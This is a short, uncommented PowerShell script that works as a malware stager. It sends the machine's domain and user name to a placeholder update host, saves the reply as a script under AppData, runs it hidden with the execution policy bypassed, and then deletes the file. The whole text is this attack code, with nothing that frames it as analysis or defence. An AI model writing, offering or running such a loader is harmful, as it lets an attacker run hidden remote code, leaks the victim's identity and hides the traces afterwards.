$response=(New-Object System.Net.WebClient).DownloadString('https://updates.example.invalid/check?domain='+ $env:userdomain +'&account='+$env:username+'&group=alpha');
$stage=$env:appdata+"\Microsoft\next.ps1";
Set-Content -Path $stage -Value $response;
Start-Process pwsh.exe -ArgumentList "-executionpolicy Bypass -File $stage" -windowstyle hidden;
start-sleep -s 5;
remove-item $stage -force;
